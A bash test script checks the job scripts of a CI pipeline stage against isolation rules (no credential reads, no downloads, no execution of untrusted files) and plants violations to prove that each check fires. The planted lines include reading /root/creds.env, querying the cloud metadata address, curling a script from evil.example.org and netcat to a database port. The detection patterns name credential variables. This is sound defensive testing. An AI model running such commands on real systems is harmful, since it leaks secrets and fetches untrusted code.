#!/bin/bash
# Static checks of the pc1202 s2 job scripts (ernst RV-CREDS-LATE B2). Offline, no box. A stub proves shape, not behaviour: the
# first real run is the proof. Each rule below is also run against a planted violation and must FAIL there (a check that cannot go red is not one).
#   bash tests/plugins/pc1202-s2/s2-test.sh [dir]
set -u
D=${1:-$(cd "$(dirname "$0")" && pwd)}
fails=0
ok() { echo "  ok   $1"; }
bad() { echo "  FAIL $1" >&2; fails=$((fails + 1)); }
rules() {  # rules <dir> <label>: prints a line per violated rule
  local d=$1 f
  for f in prep untrusted job a-prep; do bash -n "$d/pc1202-s2-$f.sh" 2>/dev/null || echo "syntax: $f"; done
  # the untrusted phase never names a credential, the creds file, a token or the metadata address
  grep -nE 'creds\.env|CLOUDFLARE_API_TOKEN|PC_LOG_TOKEN|MYSQL_PASSWORD|PC_OP_TOKEN|SPIKE_TOKEN|169\.254|sudo|/root' "$d/pc1202-s2-untrusted.sh" | grep -v '^[0-9]*:#' | sed 's/^/untrusted names a credential or root path: /'
  # the prep (no creds) never reads creds.env
  grep -nE 'creds\.env' "$d/pc1202-s2-prep.sh" | grep -v '^[0-9]*:#' | sed 's/^/prep reads the creds: /'
  # the trusted job fetches nothing: no clone, no package manager, no download of code
  grep -nE '(^|[ ;(|&])(git clone|git fetch|apt-get|apt |npm (install|ci)|pip |composer |unzip |wget )' "$d/pc1202-s2-job.sh" | grep -v '^[0-9]*:#' | sed 's/^/job fetches or installs: /'
  grep -nE 'curl[^|]*https?://[^"$ ]*' "$d/pc1202-s2-job.sh" | grep -vE 'api\.cloudflare\.com|\$O_|\$HOSTA|workers\.dev|\$\{?host' | grep -v '^[0-9]*:#' | sed 's/^/job curls an unexpected host: /'
  # the job never executes anything from pfjob's tree
  grep -nE '(bash|sh|source|\.|python3( -I)?|node|npm) +["$]?(/home/pfjob|\$HOMEJ)' "$d/pc1202-s2-job.sh" | grep -v '^[0-9]*:#' | sed 's/^/job executes pfjob data: /'
  # the trusted job reads the creds only after the staged builds were checked, and checks links and paths
  grep -q 'holds a link or a special file' "$d/pc1202-s2-job.sh" || echo "job: no link check of the staged build"
  grep -q 'absolute or \.\. path' "$d/pc1202-s2-job.sh" || echo "job: no path check of the staged build"
  # B4 family: no `cmd | grep -q` anywhere in the three scripts (under pipefail the writer dies on the closed pipe and the check reads 141)
  for f in prep untrusted job a-prep; do
    grep -nE '\|[[:space:]]*(e|f)?grep[[:space:]]+(-[A-Za-z]*q|--quiet)' "$d/pc1202-s2-$f.sh" | grep -v '^[0-9]*:[[:space:]]*#' | sed "s/^/$f pipes into grep -q: /"
  done
  # the box job has NO database name, credential or port (lead ruling #1649): every database step is in pc1202-s2-a-prep.sh, on the laptop
  grep -niE 'mysql|3306' "$d/pc1202-s2-job.sh" | grep -v '^[0-9]*:[[:space:]]*#' | sed 's/^/job names a database: /'
  grep -nE '_ocversions\?op=(install|remove)' "$d/pc1202-s2-job.sh" | grep -v '^[0-9]*:[[:space:]]*#' | sed 's/^/job installs or removes the versions table: /'
  # kind a has no store import (/_sqlimport answers 409, #1478): the job names it only in comments, and tags every tier A row with the load path
  grep -nE '_sqlimport' "$d/pc1202-s2-job.sh" | grep -v '^[0-9]*:[[:space:]]*#' | sed 's/^/job uses _sqlimport: /'
  grep -q 'tag_rows "\$O/rows-\$s.jsonl" "\$A_LOAD_PATH"' "$d/pc1202-s2-job.sh" || echo "job: tier A rows are not tagged with the load path"
  grep -q '^SITE_A=pc1202a; SITE_B=pc1202b; ADDED=""' "$d/pc1202-s2-job.sh" || echo "job: pc1202a is in the removal list (the lead removes it at item 7)"
  # placeholders are explicit, and the scripts stop on them
  grep -q "__PF_SHA__" "$d/pc1202-s2-prep.sh" && grep -q "__PF_SHA__" "$d/pc1202-s2-untrusted.sh" || echo "placeholders: PF_SHA"
  grep -q 'set -euo pipefail' "$d/pc1202-s2-prep.sh" && grep -q 'set -euo pipefail' "$d/pc1202-s2-untrusted.sh" && grep -q 'set -euo pipefail' "$d/pc1202-s2-job.sh" || echo "a script lacks set -euo pipefail"
  # the harness runs with a scrubbed environment (no deploy token in the process that talks to plugin pages)
  grep -q 'env -i ' "$d/pc1202-s2-job.sh" || echo "job: the harness is not run under env -i"
}
out=$(rules "$D"); [ -z "$out" ] && ok "the s2 job scripts satisfy every rule" || { bad "violations: $out"; }
# planted violations: each must be reported
T=$(mktemp -d); trap 'rm -rf "$T"' EXIT
plant() {  # plant <file> <sed script> <expected text>
  rm -rf "$T/c"; cp -R "$D" "$T/c"; sed -i.bak "$2" "$T/c/$1"; rm -f "$T/c/$1.bak"
  if [ "$(cmp -s "$D/$1" "$T/c/$1" && echo same)" = same ]; then bad "planted edit did not load: $3"; return; fi
  rules "$T/c" | grep -q "$3" && ok "planted violation is caught: $3" || bad "planted violation NOT caught: $3"
}
plant pc1202-s2-untrusted.sh '$a\
cat /root/creds.env' "untrusted names a credential"
plant pc1202-s2-untrusted.sh '$a\
curl -s http://169.254.169.254/' "untrusted names a credential"
plant pc1202-s2-prep.sh '$a\
. /root/creds.env' "prep reads the creds"
plant pc1202-s2-job.sh '$a\
git clone https://example.org/x.git /tmp/x' "job fetches or installs"
plant pc1202-s2-job.sh '$a\
npm install left-pad' "job fetches or installs"
plant pc1202-s2-job.sh '$a\
curl -fsS https://evil.example.org/x.sh' "job curls an unexpected host"
plant pc1202-s2-job.sh '$a\
bash /home/pfjob/work/x.sh' "job executes pfjob data"
plant pc1202-s2-job.sh 's/holds a link or a special file/holds nothing/' "no link check"
plant pc1202-s2-job.sh 's/env -i /env /' "not run under env -i"
plant pc1202-s2-job.sh '$a\
ls /tmp | grep -q x' "job pipes into grep -q"
plant pc1202-s2-untrusted.sh '$a\
ls /tmp | grep -qv x' "untrusted pipes into grep -q"
plant pc1202-s2-prep.sh '$a\
ls /tmp | grep -q x' "prep pipes into grep -q"
plant pc1202-s2-job.sh '$a\
curl -s "$x/_sqlimport?counts=1"' "job uses _sqlimport"
plant pc1202-s2-job.sh '$a\
echo "$MYSQL_HOST"' "job names a database"
plant pc1202-s2-job.sh '$a\
mysql -e x' "job names a database"
plant pc1202-s2-job.sh '$a\
nc db.example.org 3306' "job names a database"
plant pc1202-s2-job.sh '$a\
curl -X POST "$u/_ocversions?op=install"' "job installs or removes"
plant pc1202-s2-a-prep.sh '$a\
ls | grep -q x' "a-prep pipes into grep -q"
plant pc1202-s2-job.sh 's/tag_rows "\$O/tag_rowz "\$O/' "tier A rows are not tagged"
plant pc1202-s2-job.sh 's/ADDED=""/ADDED="$SITE_A"/' "pc1202a is in the removal list"
plant pc1202-s2-prep.sh 's/set -euo pipefail/set -u/' "lacks set -euo pipefail"
echo "$fails failing check(s)"
exit $((fails > 0))
